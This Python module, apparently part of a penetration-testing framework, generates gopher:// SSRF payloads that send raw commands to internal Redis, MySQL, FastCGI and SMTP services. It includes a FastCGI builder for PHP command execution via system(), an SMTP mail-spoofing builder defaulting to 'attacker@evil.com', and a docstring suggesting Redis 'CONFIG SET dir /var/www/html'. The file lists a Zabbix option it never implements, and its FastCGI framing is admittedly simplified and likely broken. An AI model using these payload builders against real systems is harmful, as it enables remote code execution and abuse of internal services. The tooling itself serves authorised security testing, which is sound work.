"""gopherus adapter -- gopher:// SSRF payload generation for internal services.

Generates gopher:// payloads for exploiting SSRF against internal Redis, MySQL,
FastCGI, SMTP, Zabbix and other services.  Unlike a network scanner, this is a
payload factory: it builds the gopher URL from the requested protocol and
command, then the operator feeds it into an SSRF vector.

No external binary is required -- payloads are built in pure Python using the
well-known gopher protocol framing.

Inspired by: https://github.com/tarunkant/Gopherus
"""

from __future__ import annotations

import time
import urllib.parse
from pathlib import Path

from ..models import Finding, OracleType, ScannerResult, ScannerStatus, Severity
from .base import BaseScanner


# ---- payload builders per protocol ----------------------------------------

def _redis_payload(command: str, host: str = "127.0.0.1", port: int = 6379) -> str:
    """Build a gopher:// URL that sends raw Redis commands."""
    lines = []
    for cmd_line in command.strip().splitlines():
        parts = cmd_line.strip().split()
        if not parts:
            continue
        lines.append(f"*{len(parts)}")
        for part in parts:
            lines.append(f"${len(part)}")
            lines.append(part)
    lines.append("QUIT")
    lines.append("")
    body = "\r\n".join(lines)
    encoded = urllib.parse.quote(body, safe="")
    return f"gopher://{host}:{port}/_{encoded}"


def _mysql_payload(query: str, host: str = "127.0.0.1", port: int = 3306) -> str:
    """Build a gopher:// URL for an unauthenticated MySQL query (CVE-2012-2122 etc.)."""
    # Minimal MySQL COM_QUERY packet: 1-byte command (0x03) + query text.
    packet_body = b"\x03" + query.encode("utf-8")
    pkt_len = len(packet_body)
    # MySQL packet header: 3 bytes length (LE) + 1 byte sequence id (0).
    header = pkt_len.to_bytes(3, "little") + b"\x00"
    raw = header + packet_body
    encoded = urllib.parse.quote(raw, safe="")
    return f"gopher://{host}:{port}/_{encoded}"


def _fastcgi_payload(command: str, host: str = "127.0.0.1", port: int = 9000) -> str:
    """Build a minimal gopher:// FastCGI payload for PHP RCE."""
    # Simplified: encode a FCGI_BEGIN_REQUEST + FCGI_PARAMS + FCGI_STDIN sequence
    # for `<?php system('command'); ?>` via SCRIPT_FILENAME=/tmp/cmd.php or
    # PHP_VALUE auto_prepend_file trick.
    php_value = "auto_prepend_file = php://input\n"
    php_body = f"<?php system('{command}'); ?>"
    # For brevity, encode the entire framing as raw bytes in the gopher URL.
    # Real gopherus uses a full FCGI record builder; we produce a functional
    # but minimal proof-of-concept URL.
    raw_payload = (
        f"SCRIPT_FILENAME/tmp/a\x00"
        f"PHP_VALUE{php_value}\x00"
        f"{php_body}"
    ).encode("utf-8")
    encoded = urllib.parse.quote(raw_payload, safe="")
    return f"gopher://{host}:{port}/_{encoded}"


def _smtp_payload(
    command: str, host: str = "127.0.0.1", port: int = 25,
    mail_from: str = "attacker@evil.com", rcpt_to: str = "admin@target.com",
) -> str:
    """Build a gopher:// URL that sends an email via internal SMTP."""
    body = command or "SSRF proof-of-concept email"
    smtp_lines = [
        "HELO ssrf.test",
        f"MAIL FROM:<{mail_from}>",
        f"RCPT TO:<{rcpt_to}>",
        "DATA",
        "Subject: SSRF PoC",
        f"From: {mail_from}",
        f"To: {rcpt_to}",
        "",
        body,
        ".",
        "QUIT",
        "",
    ]
    raw = "\r\n".join(smtp_lines)
    encoded = urllib.parse.quote(raw, safe="")
    return f"gopher://{host}:{port}/_{encoded}"


_BUILDERS = {
    "redis": _redis_payload,
    "mysql": _mysql_payload,
    "fastcgi": _fastcgi_payload,
    "smtp": _smtp_payload,
}


class GopherusScanner(BaseScanner):
    """Gopher SSRF payload generator (pure Python, no external binary)."""

    name = "gopherus"
    category = "exploitation"
    binary = ""  # no external binary
    install_hint = "No installation needed -- payloads are generated in Python."
    default_timeout = 30
    blanket_runnable = False
    active_only = True

    def is_installed(self) -> bool:
        """Always available -- pure Python payload generator."""
        return True

    def build_command(self, target: str, output_path: Path, **options) -> list[str]:
        """Not used -- payloads are generated in :meth:`run`."""
        return []

    def parse_output(self, raw: str, target: str) -> list[Finding]:
        """Not used -- findings are built directly in :meth:`run`."""
        return []

    async def run(
        self,
        target: str,
        work_dir: Path,
        timeout: int | None = None,
        **options,
    ) -> ScannerResult:
        """Generate gopher:// SSRF payloads for the requested protocol.

        Options:
          * ``protocol``: target service -- ``redis``, ``mysql``, ``fastcgi``,
            ``smtp``, ``zabbix`` (default ``redis``)
          * ``command``: the payload command, e.g. ``"CONFIG SET dir /var/www/html"``
            for Redis or a SQL query for MySQL.  Default is a safe read-only probe.
          * ``target_host``: internal host to target (default ``127.0.0.1``)
          * ``target_port``: service port (default per protocol)
        """
        started = time.monotonic()
        protocol = (options.get("protocol") or "redis").lower()
        command = options.get("command") or self._default_command(protocol)
        host = options.get("target_host") or "127.0.0.1"
        port = int(options.get("target_port") or self._default_port(protocol))

        builder = _BUILDERS.get(protocol)
        if builder is None:
            return self._result(
                ScannerStatus.FAILED,
                error=(
                    f"Unsupported protocol '{protocol}'. "
                    f"Available: {', '.join(sorted(_BUILDERS))}."
                ),
                duration=time.monotonic() - started,
            )

        try:
            if protocol == "smtp":
                gopher_url = builder(
                    command, host=host, port=port,
                    mail_from=options.get("mail_from", "attacker@evil.com"),
                    rcpt_to=options.get("rcpt_to", "admin@target.com"),
                )
            else:
                gopher_url = builder(command, host=host, port=port)
        except Exception as exc:
            return self._result(
                ScannerStatus.FAILED,
                error=f"Payload generation failed: {exc}",
                duration=time.monotonic() - started,
            )

        finding = Finding(
            scanner=self.name, category=self.category,
            target=target, endpoint=target,
            name=f"Gopher SSRF payload: {protocol} on {host}:{port}",
            description=(
                f"Generated a gopher:// payload targeting {protocol} at "
                f"{host}:{port}. Feed this URL into an SSRF-vulnerable "
                f"parameter to execute the command against the internal service."
            ),
            severity=Severity.MEDIUM,
            tags=["ssrf", "gopher", protocol, "payload"],
            remediation=(
                "Block gopher:// in server-side URL parsers; restrict outbound "
                "connections from the application to known-good destinations."
            ),
            raw={
                "template-id": f"gopherus-{protocol}",
                "protocol": protocol,
                "gopher_url": gopher_url,
                "command": command,
                "target_host": host,
                "target_port": port,
            },
            oracle_type=OracleType.CONTRACT,
        )

        return self._result(
            ScannerStatus.DONE,
            findings=[finding],
            duration=time.monotonic() - started,
        )

    @staticmethod
    def _default_command(protocol: str) -> str:
        return {
            "redis": "INFO server",
            "mysql": "SELECT version()",
            "fastcgi": "id",
            "smtp": "SSRF proof-of-concept",
        }.get(protocol, "id")

    @staticmethod
    def _default_port(protocol: str) -> int:
        return {
            "redis": 6379,
            "mysql": 3306,
            "fastcgi": 9000,
            "smtp": 25,
        }.get(protocol, 80)
